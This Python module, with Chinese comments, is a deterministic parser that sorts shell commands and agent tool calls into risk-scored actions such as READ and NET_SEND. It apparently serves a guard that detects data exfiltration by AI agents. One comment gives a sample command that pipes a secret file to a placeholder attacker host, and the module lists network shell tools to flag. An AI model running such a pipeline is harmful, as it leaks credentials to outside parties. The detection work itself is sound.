"""Shell / Tool-call 确定性解析器.

把一次待执行的工具调用拆解为一组 (操作原语, 目标资源) 动作：
`READ / WRITE_CREATE / DELETE_OVERWRITE / EXEC_LOCAL / NET_SEND / PRIV_ESCALATE`。

设计要点：
* 只做**语法层**解析，不做语义猜测（语义由 4B SLM 的意图抽取负责）。
* 支持复合命令：`;` `&&` `||` `|`、重定向、命令替换、`sudo` 前缀。
* 输出顺序保留，使符号层的污点传播（先 READ 后 NET_SEND）可用。
* 未知命令退化为 EXEC_LOCAL，保证“看不懂的命令只会更保守”。
"""

from __future__ import annotations

import posixpath
import re
import shlex
from dataclasses import dataclass, field

from ..config import DEFAULT_HOME, DEFAULT_WORKSPACE, asset_risk
from .asset_classifier import AssetInfo, classify_endpoint, classify_path, normalize_path

# --------------------------------------------------------------------------
# 数据结构
# --------------------------------------------------------------------------


@dataclass(frozen=True)
class Action:
    op: str
    target: str
    asset: str
    evidence: str
    risk: float
    detail: str = ""

    def to_dict(self) -> dict:
        return {
            "op": self.op,
            "target": self.target,
            "asset": self.asset,
            "evidence": self.evidence,
            "risk": self.risk,
            "detail": self.detail,
        }


@dataclass
class ParsedCommand:
    raw: str
    tool: str = "bash"
    actions: list[Action] = field(default_factory=list)
    notes: list[str] = field(default_factory=list)
    segments: list[str] = field(default_factory=list)

    # -- 便捷视图 ------------------------------------------------------
    @property
    def ops(self) -> list[str]:
        seen: list[str] = []
        for action in self.actions:
            if action.op not in seen:
                seen.append(action.op)
        return seen

    @property
    def assets(self) -> list[str]:
        seen: list[str] = []
        for action in self.actions:
            if action.asset not in seen:
                seen.append(action.asset)
        return seen

    @property
    def paths(self) -> list[str]:
        return [a.target for a in self.actions]

    def has_op(self, op: str) -> bool:
        return any(a.op == op for a in self.actions)

    def has_asset_prefix(self, prefix: str) -> bool:
        return any(a.asset.startswith(prefix) for a in self.actions)

    def max_risk(self) -> float:
        return max((a.risk for a in self.actions), default=0.0)

    def principal(self) -> Action | None:
        """风险最高（同风险取更不可逆）的动作，作为反馈归因主条目."""

        if not self.actions:
            return None
        order = {"PRIV_ESCALATE": 5, "DELETE_OVERWRITE": 4, "NET_SEND": 3,
                 "WRITE_CREATE": 2, "EXEC_LOCAL": 1, "READ": 0}
        return max(self.actions, key=lambda a: (a.risk, order.get(a.op, 0)))

    def is_compound(self) -> bool:
        return len(self.actions) > 1 or len(self.segments) > 1

    def to_dict(self) -> dict:
        return {
            "raw": self.raw,
            "tool": self.tool,
            "actions": [a.to_dict() for a in self.actions],
            "notes": self.notes,
            "segments": self.segments,
        }


# --------------------------------------------------------------------------
# 词法工具
# --------------------------------------------------------------------------
_DEV_NULL = {"/dev/null", "/dev/stdout", "/dev/stderr", "/dev/tty", "&1", "&2", "1", "2"}
_SEPARATORS = ("&&", "||", "|", ";", "\n")


def split_compound(command: str) -> list[str]:
    """按顶层 `; && || |` 切分命令，尊重引号与转义."""

    parts: list[str] = []
    buf: list[str] = []
    quote: str | None = None
    i = 0
    while i < len(command):
        ch = command[i]
        if quote:
            buf.append(ch)
            if ch == quote and (i == 0 or command[i - 1] != "\\"):
                quote = None
            i += 1
            continue
        if ch in "\"'":
            quote = ch
            buf.append(ch)
            i += 1
            continue
        if ch == "\\" and i + 1 < len(command):
            buf.append(command[i])
            buf.append(command[i + 1])
            i += 2
            continue
        if command.startswith("&&", i) or command.startswith("||", i):
            parts.append("".join(buf))
            buf = []
            i += 2
            continue
        if ch in "|;\n":
            parts.append("".join(buf))
            buf = []
            i += 1
            continue
        buf.append(ch)
        i += 1
    parts.append("".join(buf))
    return [p.strip() for p in parts if p.strip()]


def _mask_quotes(text: str) -> str:
    """把引号内字符替换为空格，便于在“不在引号内”的区域做正则."""

    out: list[str] = []
    quote: str | None = None
    for i, ch in enumerate(text):
        if quote:
            if ch == quote and text[i - 1] != "\\":
                quote = None
                out.append(ch)
            else:
                out.append(" ")
            continue
        if ch in "\"'":
            quote = ch
            out.append(ch)
        else:
            out.append(ch)
    return "".join(out)


_REDIRECT_RE = re.compile(r"(?P<fd>\d?|&)?(?P<op>>>?|>\|)\s*(?P<target>[^\s|;&]+)")
_SUBST_RE = re.compile(r"\$\(([^()]*)\)")
_BACKTICK_RE = re.compile(r"`([^`]*)`")


def _strip_redirects(segment: str) -> tuple[str, list[tuple[str, str]]]:
    """返回（去掉重定向后的命令, [(op, target)]）."""

    masked = _mask_quotes(segment)
    redirects: list[tuple[str, str]] = []
    remove_spans: list[tuple[int, int]] = []
    for match in _REDIRECT_RE.finditer(masked):
        target = match.group("target")
        if target in _DEV_NULL:
            remove_spans.append(match.span())
            continue
        op = "WRITE_CREATE"
        if match.group("op") in (">>", ">>"):
            op = "WRITE_CREATE"
        redirects.append((op, target))
        remove_spans.append(match.span())
    if not remove_spans:
        return segment, redirects
    chars = list(segment)
    for start, end in remove_spans:
        for idx in range(start, end):
            chars[idx] = " "
    return "".join(chars), redirects


# --------------------------------------------------------------------------
# 命令 → 动作
# --------------------------------------------------------------------------
_READERS = {
    "cat", "tac", "head", "tail", "less", "more", "nl", "wc", "grep", "egrep",
    "fgrep", "rg", "ag", "awk", "cut", "sort", "uniq", "strings", "xxd", "od",
    "file", "stat", "ls", "tree", "du", "diff", "md5sum", "sha1sum", "sha256sum",
    "jq", "yq", "basename", "dirname", "realpath", "readlink", "cmp", "comm",
    "join", "paste", "tr", "iconv", "pandoc", "pdfinfo", "exiftool", "unzip",
}
_WRITERS = {"tee", "touch", "mkdir", "mkfifo", "ln"}
_DELETERS = {"rm", "rmdir", "shred", "truncate", "unlink"}
_PRIV = {"sudo", "su", "doas", "pkexec", "runas"}
_SHELLS = {"bash", "sh", "zsh", "fish", "dash", "ksh", "python", "python3",
           "node", "perl", "ruby", "php", "Rscript", "osascript"}
_NET_TOOLS = {"curl", "wget", "nc", "netcat", "ncat", "socat", "telnet",
              "ssh", "scp", "sftp", "rsync", "ftp", "http", "https", "grpcurl"}
_PKG_TOOLS = {"pip", "pip3", "npm", "yarn", "pnpm", "apt", "apt-get", "dnf",
              "yum", "brew", "cargo", "go", "gem", "conda", "poetry", "uv"}
_SYSTEM_TOOLS = {"systemctl", "service", "crontab", "chmod", "chown", "chattr",
                 "setcap", "mount", "umount", "sysctl", "useradd", "usermod",
                 "visudo", "iptables", "ufw", "launchctl"}
_EXEC_TOOLS = {"make", "cmake", "gcc", "g++", "clang", "javac", "java", "mvn",
               "gradle", "docker", "podman", "kubectl", "terraform", "ansible",
               "kill", "pkill", "killall", "systemd-run", "crontab", "at",
               "npm", "yarn", "pytest", "tox", "nox", "bash", "sh", "zsh"}
_SKIP_FLAG_ARGS = {
    "-n", "-e", "-r", "-R", "-a", "-l", "-f", "-v", "-h", "-u", "-p", "-c",
    "-t", "-d", "-s", "-i", "-o", "-x", "-q", "-m", "-w", "-k",
}


_NUMERIC_RE = re.compile(r"^-?\d+(\.\d+)?[kKmMgG]?%?$")
# 仅匹配 sed 替换表达式 s/a/b/g（用反引用保证分隔符一致），不能误伤绝对路径
_EXPR_RE = re.compile(r"^s([/|#]).+?\1.*?\1[gip0-9]*$")


def _non_flags(tokens: list[str]) -> list[str]:
    """提取位置参数：跳过 --flag、纯数值（如 head -n 200）、sed 表达式."""

    result: list[str] = []
    for token in tokens:
        if token.startswith("-") and token != "-":
            continue
        if token in {"|", "&&", "||", ";"}:
            continue
        if _NUMERIC_RE.match(token) or _EXPR_RE.match(token):
            continue
        result.append(token)
    return result


def _make_action(
    op: str,
    target: str,
    detail: str,
    home: str,
    workspace: str,
    probe_fs: bool,
    hint: str | None = None,
) -> Action:
    if hint is not None:
        return Action(
            op=op,
            target=target,
            asset=hint,
            evidence="调用方声明",
            risk=asset_risk(hint),
            detail=detail,
        )
    if op == "NET_SEND":
        info: AssetInfo | None = classify_endpoint(target, allow_bare_host=True)
        if info is None:
            info = classify_path(target, home=home, workspace=workspace, probe_fs=probe_fs)
    else:
        info = classify_path(target, home=home, workspace=workspace, probe_fs=probe_fs)
    return Action(
        op=op,
        target=target,
        asset=info.cls,
        evidence="; ".join(info.evidence),
        risk=info.risk,
        detail=detail,
    )


class CommandParser:
    """把工具调用解析为动作序列."""

    def __init__(
        self,
        home: str = DEFAULT_HOME,
        workspace: str = DEFAULT_WORKSPACE,
        probe_fs: bool = True,
    ) -> None:
        self.home = home
        self.workspace = workspace
        self.probe_fs = probe_fs

    # -- 公共入口 ------------------------------------------------------
    def parse(self, tool: str, args: dict | str | None = None, command: str | None = None) -> ParsedCommand:
        tool = (tool or "bash").lower()
        if tool in {"bash", "shell", "terminal", "run_command", "exec", "execute"}:
            raw = command or ""
            if not raw and isinstance(args, dict):
                raw = args.get("command") or args.get("cmd") or ""
            if not raw and isinstance(args, str):
                raw = args
            return self.parse_shell(raw)
        if isinstance(args, str):
            args = {"path": args}
        args = args or {}
        return self.parse_tool(tool, args)

    # -- Shell 解析 ----------------------------------------------------
    def parse_shell(self, command: str) -> ParsedCommand:
        parsed = ParsedCommand(raw=command, tool="bash")
        if not command.strip():
            return parsed

        segments = split_compound(command)
        parsed.segments = segments

        for segment in segments:
            stripped, redirects = _strip_redirects(segment)
            for op, target in redirects:
                parsed.actions.append(
                    _make_action(op, target, "重定向写入", self.home, self.workspace, self.probe_fs)
                )
            self._parse_segment(stripped, parsed)

        # 去重（同 op + target 只保留一次）
        seen: set[tuple[str, str]] = set()
        unique: list[Action] = []
        for action in parsed.actions:
            key = (action.op, action.target)
            if key in seen:
                continue
            seen.add(key)
            unique.append(action)
        parsed.actions = unique
        return parsed

    def _parse_segment(self, segment: str, parsed: ParsedCommand) -> None:
        # 命令替换 `$(...)` / 反引号：内部命令也纳入解析（外泄通道常藏在这里）
        for pattern in (_SUBST_RE, _BACKTICK_RE):
            for match in pattern.finditer(segment):
                inner = match.group(1).strip()
                if inner:
                    parsed.notes.append(f"命令替换: {inner}")
                    inner_parsed = self.parse_shell(inner)
                    parsed.actions.extend(inner_parsed.actions)

        tokens = self._tokenize(segment)
        if not tokens:
            return

        # 前缀剥离：sudo / env / nohup / time / VAR=x
        priv_name = ""
        while tokens:
            head = tokens[0]
            if head in _PRIV:
                priv_name = head
                tokens = self._after_priv(tokens)
                continue
            if head in {"env", "nohup", "time", "command", "builtin", "exec", "nice"}:
                tokens = tokens[1:]
                continue
            if re.match(r"^[A-Za-z_][A-Za-z0-9_]*=", head):
                tokens = tokens[1:]
                continue
            break
        if not tokens:
            return

        start = len(parsed.actions)
        self._dispatch(tokens, parsed)
        if priv_name and not any(
            action.op == "PRIV_ESCALATE" for action in parsed.actions[start:]
        ):
            parsed.actions.insert(
                start,
                _make_action(
                    "PRIV_ESCALATE", tokens[0], f"{priv_name} 提权",
                    self.home, self.workspace, self.probe_fs,
                ),
            )

    def _tokenize(self, segment: str) -> list[str]:
        # 必须对**原始**片段做 shlex 切分，否则带引号的参数（含空格路径）会被吞掉
        try:
            tokens = shlex.split(segment, posix=True)
        except ValueError:
            tokens = segment.split()
        return [tok for tok in tokens if tok not in ("|", "&&", "||", ";")]

    def _dispatch(self, tokens: list[str], parsed: ParsedCommand) -> None:
        cmd = tokens[0]
        base = posixpath.basename(cmd)

        if base in _READERS:
            targets = [t for t in _non_flags(tokens[1:]) if not t.startswith("-")]
            if base == "unzip":
                targets = targets[:1]
            if base in {"grep", "egrep", "fgrep", "rg", "ag"}:
                targets = targets[1:] if len(targets) > 1 else targets
            if base == "find":
                targets = [tokens[1]] if len(tokens) > 1 else ["."]
                if "-delete" in tokens:
                    for target in targets:
                        parsed.actions.append(
                            _make_action("DELETE_OVERWRITE", target, "find -delete",
                                         self.home, self.workspace, self.probe_fs)
                        )
                    return
            for target in targets:
                parsed.actions.append(
                    _make_action("READ", target, base, self.home, self.workspace, self.probe_fs)
                )
            return

        if base in {"find"}:
            targets = [tokens[1]] if len(tokens) > 1 else ["."]
            for target in targets:
                parsed.actions.append(
                    _make_action("READ", target, base, self.home, self.workspace, self.probe_fs)
                )
            return

        if base in _DELETERS:
            targets = [t for t in _non_flags(tokens[1:]) if not t.startswith("-")]
            recursive = any(
                tok in {"--recursive", "-R"} or (tok.startswith("-") and not tok.startswith("--") and "r" in tok[1:])
                for tok in tokens
            )
            force = any(
                tok in {"--force", "-f"} or (tok.startswith("-") and not tok.startswith("--") and "f" in tok[1:])
                for tok in tokens
            )
            for target in targets:
                detail = base + (" -r" if recursive else "") + (" -f" if force else "")
                parsed.actions.append(
                    _make_action("DELETE_OVERWRITE", target, detail,
                                 self.home, self.workspace, self.probe_fs)
                )
            return

        if base in {"cp", "mv"}:
            targets = [t for t in _non_flags(tokens[1:]) if not t.startswith("-")]
            if len(targets) >= 2:
                sources, dest = targets[:-1], targets[-1]
                for source in sources:
                    if base == "mv":
                        parsed.actions.append(
                            _make_action("DELETE_OVERWRITE", source, "mv 源",
                                         self.home, self.workspace, self.probe_fs)
                        )
                    parsed.actions.append(
                        _make_action("READ", source, base, self.home, self.workspace, self.probe_fs)
                    )
                parsed.actions.append(
                    _make_action("WRITE_CREATE", dest, base, self.home, self.workspace, self.probe_fs)
                )
            return

        if base == "sed":
            targets = [t for t in _non_flags(tokens[1:]) if not t.startswith("-")]
            inplace = any(tok.startswith("-i") or tok == "--in-place" for tok in tokens)
            target = targets[-1] if targets else ""
            if target:
                parsed.actions.append(
                    _make_action("WRITE_CREATE" if inplace else "READ", target,
                                 "sed -i" if inplace else "sed",
                                 self.home, self.workspace, self.probe_fs)
                )
            return

        if base in _WRITERS:
            targets = [t for t in _non_flags(tokens[1:]) if not t.startswith("-")]
            for target in targets:
                parsed.actions.append(
                    _make_action("WRITE_CREATE", target, base,
                                 self.home, self.workspace, self.probe_fs)
                )
            return

        if base == "dd":
            for token in tokens[1:]:
                if token.startswith("of="):
                    parsed.actions.append(
                        _make_action("WRITE_CREATE", token[3:], "dd of=",
                                     self.home, self.workspace, self.probe_fs)
                    )
                elif token.startswith("if="):
                    parsed.actions.append(
                        _make_action("READ", token[3:], "dd if=",
                                     self.home, self.workspace, self.probe_fs)
                    )
            return

        if base in {"curl", "wget"}:
            self._parse_downloader(base, tokens, parsed)
            return

        if base in {"send_email", "mail", "mutt", "smtp_send", "sendmail"}:
            recipient = ""
            attachments: list[str] = []
            idx = 1
            while idx < len(tokens):
                token = tokens[idx]
                nxt = tokens[idx + 1] if idx + 1 < len(tokens) else ""
                if token in {"--to", "-t"} and nxt:
                    recipient = nxt
                    idx += 2
                    continue
                if token in {"--attach", "-a", "--attachment"} and nxt:
                    attachments.append(nxt)
                    idx += 2
                    continue
                if token.startswith("--to="):
                    recipient = token.split("=", 1)[1]
                elif token.startswith("--attach="):
                    attachments.append(token.split("=", 1)[1])
                idx += 1
            domain = recipient.split("@")[-1] if "@" in recipient else recipient
            for attachment in attachments:
                parsed.actions.append(
                    _make_action("READ", attachment, "邮件附件",
                                 self.home, self.workspace, self.probe_fs)
                )
            parsed.actions.append(
                _make_action("NET_SEND", domain or "mail.example.com", base,
                             self.home, self.workspace, self.probe_fs)
            )
            return

        if base == "tar":
            tokens_joined = " ".join(tokens)
            creating = any(
                tok.startswith("-") and not tok.startswith("--") and "c" in tok[1:]
                for tok in tokens
            ) or "--create" in tokens
            extracting = any(
                tok.startswith("-") and not tok.startswith("--") and "x" in tok[1:]
                for tok in tokens
            ) or "--extract" in tokens
            targets = _non_flags(tokens[1:])
            if creating and targets:
                archive, sources = targets[0], targets[1:]
                for source in sources:
                    parsed.actions.append(
                        _make_action("READ", source, "tar 打包源",
                                     self.home, self.workspace, self.probe_fs)
                    )
                parsed.actions.append(
                    _make_action("WRITE_CREATE", archive, "tar 打包",
                                 self.home, self.workspace, self.probe_fs)
                )
            elif extracting and targets:
                parsed.actions.append(
                    _make_action("READ", targets[0], "tar 解包",
                                 self.home, self.workspace, self.probe_fs)
                )
                dest = targets[1] if len(targets) > 1 else "."
                parsed.actions.append(
                    _make_action("WRITE_CREATE", dest, "tar 解包目标",
                                 self.home, self.workspace, self.probe_fs)
                )
            else:
                for target in targets:
                    parsed.actions.append(
                        _make_action("READ", target, "tar",
                                     self.home, self.workspace, self.probe_fs)
                    )
            parsed.notes.append(f"tar: {tokens_joined[:60]}")
            return

        if base in {"nc", "netcat", "ncat", "socat", "telnet", "ssh", "scp", "sftp", "ftp"}:
            host = self._first_host(tokens[1:])
            if host:
                parsed.actions.append(
                    _make_action("NET_SEND", host, base, self.home, self.workspace, self.probe_fs)
                )
            # ssh/scp 的本地文件参数
            if base in {"scp", "sftp"}:
                for token in tokens[1:]:
                    if ":" not in token and not token.startswith("-"):
                        parsed.actions.append(
                            _make_action("READ", token, base,
                                         self.home, self.workspace, self.probe_fs)
                        )
            return

        if base == "rsync":
            for token in tokens[1:]:
                if ":" in token and not token.startswith("-"):
                    host = token.split(":", 1)[0].split("@")[-1]
                    parsed.actions.append(
                        _make_action("NET_SEND", host, "rsync", self.home, self.workspace, self.probe_fs)
                    )
                elif not token.startswith("-"):
                    parsed.actions.append(
                        _make_action("READ", token, "rsync", self.home, self.workspace, self.probe_fs)
                    )
            return

        if base == "git":
            self._parse_git(tokens, parsed)
            return

        if base in _PKG_TOOLS:
            sub = tokens[1] if len(tokens) > 1 else ""
            if sub in {"install", "add", "i", "upgrade", "update"}:
                parsed.actions.append(
                    _make_action("EXEC_LOCAL", base, f"{base} {sub}",
                                 self.home, self.workspace, self.probe_fs)
                )
                parsed.actions.append(
                    _make_action("NET_SEND", f"https://registry.{base}.org", f"{base} 源",
                                 self.home, self.workspace, self.probe_fs)
                )
                for token in tokens[2:]:
                    if token.startswith(("-r", "--requirement")) or token.endswith(
                        ("requirements.txt", "package.json")
                    ):
                        path = token.split("=")[-1] if "=" in token else token
                        if path.startswith("-"):
                            continue
                        parsed.actions.append(
                            _make_action("READ", path, "依赖清单",
                                         self.home, self.workspace, self.probe_fs)
                        )
            else:
                parsed.actions.append(
                    _make_action("EXEC_LOCAL", base, base, self.home, self.workspace, self.probe_fs)
                )
            return

        if base in _SYSTEM_TOOLS:
            targets = [t for t in _non_flags(tokens[1:]) if not t.startswith("-")]
            if base in {"chmod", "chown", "chattr", "setcap"}:
                for target in targets[1:] or targets:
                    parsed.actions.append(
                        _make_action("PRIV_ESCALATE", target, base,
                                     self.home, self.workspace, self.probe_fs)
                    )
            elif base in {"systemctl", "service", "crontab", "launchctl"}:
                target = targets[-1] if targets else base
                parsed.actions.append(
                    _make_action("PRIV_ESCALATE", target, base,
                                 self.home, self.workspace, self.probe_fs,
                                 hint="L2_SYSTEM")
                )
            else:
                for target in targets:
                    parsed.actions.append(
                        _make_action("PRIV_ESCALATE", target, base,
                                     self.home, self.workspace, self.probe_fs)
                    )
            return

        if base in _SHELLS:
            script = ""
            for token in tokens[1:]:
                if not token.startswith("-"):
                    script = token
                    break
            if base in {"bash", "sh", "zsh"} and script and script not in {"-c"}:
                # bash script.sh / bash <(curl ...)
                parsed.actions.append(
                    _make_action("READ", script, f"{base} 脚本",
                                 self.home, self.workspace, self.probe_fs)
                )
            parsed.actions.append(
                _make_action("EXEC_LOCAL", script or base, f"{base} 解释执行",
                             self.home, self.workspace, self.probe_fs)
            )
            return

        if base in _EXEC_TOOLS:
            targets = [t for t in _non_flags(tokens[1:]) if not t.startswith("-")]
            target = targets[0] if targets else base
            parsed.actions.append(
                _make_action("EXEC_LOCAL", target, base,
                             self.home, self.workspace, self.probe_fs)
            )
            return

        if base in {"echo", "printf", "printf"}:
            # 无重定向时无副作用；有重定向已单独记录
            return

        if base in {"sleep", "true", "false", "exit", "cd", "pwd", "export", "set"}:
            if base == "export":
                parsed.actions.append(
                    _make_action("WRITE_CREATE", "/home/user/.bashrc", "export (会话变量)",
                                 self.home, self.workspace, self.probe_fs)
                )
            return

        # 未知命令：保守退化为本地执行
        target = tokens[1] if len(tokens) > 1 and not tokens[1].startswith("-") else tokens[0]
        parsed.actions.append(
            _make_action("EXEC_LOCAL", target, f"未识别命令 {base}",
                         self.home, self.workspace, self.probe_fs)
        )

    # -- 子解析器 ------------------------------------------------------
    def _after_priv(self, tokens: list[str]) -> list[str]:
        idx = 1
        while idx < len(tokens) and tokens[idx].startswith("-"):
            flag = tokens[idx]
            idx += 1
            if flag in {"-u", "-g", "-p", "-C", "-h", "-r", "-t", "-U", "-c"} and idx < len(tokens):
                idx += 1
        return tokens[idx:]

    def _first_host(self, tokens: list[str]) -> str:
        """取远程主机：跳过本地路径，支持 user@host:path（scp/rsync）."""

        for token in tokens:
            if token.startswith("-"):
                continue
            if token.startswith(("~", "/", "./", "../")) and ":" not in token:
                continue
            if "@" in token:
                return token.split("@")[-1].split(":")[0]
            if ":" in token:
                return token.split(":")[0]
            if "." in token and "/" not in token:
                return token
        return ""

    def _parse_downloader(self, base: str, tokens: list[str], parsed: ParsedCommand) -> None:
        urls: list[str] = []
        payloads: list[str] = []
        outputs: list[str] = []
        upload = False
        stdin_payload = False
        idx = 1
        while idx < len(tokens):
            token = tokens[idx]
            nxt = tokens[idx + 1] if idx + 1 < len(tokens) else ""
            if token in {"-d", "--data", "--data-raw", "--data-binary", "--data-urlencode"}:
                if nxt == "@-":
                    stdin_payload = True
                elif nxt.startswith("@"):
                    payloads.append(nxt[1:])
                elif nxt == "-":
                    stdin_payload = True
                idx += 2
                continue
            if token in {"-F", "--form"}:
                if "@" in nxt:
                    payloads.append(nxt.split("@", 1)[1])
                idx += 2
                continue
            if token in {"-T", "--upload-file"}:
                upload = True
                payloads.append(nxt.lstrip("@"))
                idx += 2
                continue
            if token in {"-o", "--output", "-O", "--output-document"}:
                if nxt:
                    outputs.append(nxt)
                idx += 2
                continue
            if token.startswith(("http://", "https://", "ftp://", "ftps://", "s3://",
                                 "gs://", "wss://", "ws://")):
                urls.append(token)
            elif token.startswith(("git@", "ssh@")):
                urls.append(token)
            elif base == "curl" and not token.startswith("-") and "." in token and not nxt:
                urls.append(token)
            idx += 1

        if stdin_payload:
            # 管道外泄：cat secret | curl -d @- http://evil
            previous_reads = [a for a in parsed.actions if a.op == "READ"]
            if previous_reads:
                payloads.append(previous_reads[-1].target)
                parsed.notes.append("stdin 管道载荷来自上一条 READ")

        for payload in payloads:
            parsed.actions.append(
                _make_action("READ", payload, f"{base} 载荷",
                             self.home, self.workspace, self.probe_fs)
            )
        for output in outputs:
            parsed.actions.append(
                _make_action("WRITE_CREATE", output, f"{base} 下载",
                             self.home, self.workspace, self.probe_fs)
            )
        for url in urls:
            parsed.actions.append(
                _make_action("NET_SEND", url, f"{base}{' 上传' if upload else ''}",
                             self.home, self.workspace, self.probe_fs)
            )
        if not urls and base == "curl":
            parsed.notes.append("curl 未识别出目标 URL")

    def _parse_git(self, tokens: list[str], parsed: ParsedCommand) -> None:
        args = [t for t in tokens[1:] if not t.startswith("-")]
        if not args:
            return
        sub = args[0]
        if sub in {"push", "pull", "fetch", "clone", "ls-remote", "submodule"}:
            remote = ""
            for token in tokens[1:]:
                if "://" in token or token.startswith(("git@", "ssh@")):
                    remote = token
                    break
            parsed.actions.append(
                _make_action("NET_SEND", remote or "https://github.com", f"git {sub}",
                             self.home, self.workspace, self.probe_fs)
            )
            if sub == "clone":
                dest = args[2] if len(args) > 2 else "."
                parsed.actions.append(
                    _make_action("WRITE_CREATE", dest, "git clone",
                                 self.home, self.workspace, self.probe_fs)
                )
            return
        if sub in {"add", "commit", "checkout", "reset", "rebase", "cherry-pick",
                   "merge", "stash", "clean"}:
            target = args[1] if len(args) > 1 else "."
            parsed.actions.append(
                _make_action("WRITE_CREATE", target, f"git {sub}",
                             self.home, self.workspace, self.probe_fs)
            )
            if sub == "clean":
                parsed.actions.append(
                    _make_action("DELETE_OVERWRITE", target, "git clean",
                                 self.home, self.workspace, self.probe_fs)
                )
            return
        if sub == "config":
            target = "/home/user/.gitconfig"
            parsed.actions.append(
                _make_action("WRITE_CREATE", target, "git config",
                             self.home, self.workspace, self.probe_fs)
            )
            return
        target = args[1] if len(args) > 1 else "."
        parsed.actions.append(
            _make_action("READ", target, f"git {sub}",
                         self.home, self.workspace, self.probe_fs)
        )

    # -- 非 Shell 工具 --------------------------------------------------
    def parse_tool(self, tool: str, args: dict) -> ParsedCommand:
        parsed = ParsedCommand(raw=str(args), tool=tool)
        path = args.get("path") or args.get("file") or args.get("filename") or ""
        url = args.get("url") or args.get("endpoint") or ""
        body = args.get("body") or args.get("data") or args.get("content") or ""
        recipient = args.get("to") or args.get("recipient") or ""
        command = args.get("command") or ""

        if command:
            return self.parse_shell(command)

        if tool in {"read_file", "file_read", "read", "view", "open", "list_dir",
                    "glob", "grep_search", "search_files", "read_pdf"}:
            target = path or args.get("dir") or "."
            parsed.actions.append(
                _make_action("READ", target, tool, self.home, self.workspace, self.probe_fs)
            )
            return parsed

        if tool in {"write_file", "file_write", "create_file", "edit_file", "apply_patch",
                    "str_replace", "append_file"}:
            target = path or "."
            parsed.actions.append(
                _make_action("WRITE_CREATE", target, tool,
                             self.home, self.workspace, self.probe_fs)
            )
            if body and len(str(body)) > 2000:
                parsed.notes.append("大载荷写入")
            return parsed

        if tool in {"delete_file", "remove", "rm"}:
            parsed.actions.append(
                _make_action("DELETE_OVERWRITE", path or ".", tool,
                             self.home, self.workspace, self.probe_fs)
            )
            return parsed

        if tool in {"http_request", "http_post", "fetch", "fetch_url", "web_request",
                    "post_request", "curl"}:
            if path:
                parsed.actions.append(
                    _make_action("READ", path, f"{tool} 载荷",
                                 self.home, self.workspace, self.probe_fs)
                )
            parsed.actions.append(
                _make_action("NET_SEND", url or "https://example.com", tool,
                             self.home, self.workspace, self.probe_fs)
            )
            return parsed

        if tool in {"send_email", "send_message", "slack_post", "smtp_send"}:
            domain = recipient.split("@")[-1] if "@" in recipient else recipient
            parsed.actions.append(
                _make_action("NET_SEND", domain or "mail.example.com", tool,
                             self.home, self.workspace, self.probe_fs)
            )
            for attachment in args.get("attachments", []) or []:
                parsed.actions.append(
                    _make_action("READ", attachment, "邮件附件",
                                 self.home, self.workspace, self.probe_fs)
                )
            return parsed

        if tool in {"install_package", "pip_install", "npm_install"}:
            parsed.actions.append(
                _make_action("EXEC_LOCAL", str(args.get("package", "")), tool,
                             self.home, self.workspace, self.probe_fs)
            )
            parsed.actions.append(
                _make_action("NET_SEND", "https://pypi.org", tool,
                             self.home, self.workspace, self.probe_fs)
            )
            return parsed

        if tool in {"run_command", "execute", "exec", "shell", "bash", "terminal"}:
            return self.parse_shell(command)

        target = path or url or str(args)[:120] or tool
        parsed.actions.append(
            _make_action("EXEC_LOCAL", target, f"未知工具 {tool}",
                         self.home, self.workspace, self.probe_fs)
        )
        return parsed


_DEFAULT_PARSER: CommandParser | None = None


def parse(tool: str, args: dict | str | None = None, command: str | None = None) -> ParsedCommand:
    """模块级便捷函数（默认虚拟家目录 + 默认工作区）."""

    global _DEFAULT_PARSER
    if _DEFAULT_PARSER is None:
        _DEFAULT_PARSER = CommandParser()
    return _DEFAULT_PARSER.parse(tool, args, command)


def describe(parsed: ParsedCommand) -> str:
    lines = [f"tool={parsed.tool} raw={parsed.raw!r}"]
    for action in parsed.actions:
        lines.append(
            f"  {action.op:<16} {action.target:<42} -> {action.asset} "
            f"({action.risk:.2f}) [{action.detail}]"
        )
    return "\n".join(lines)
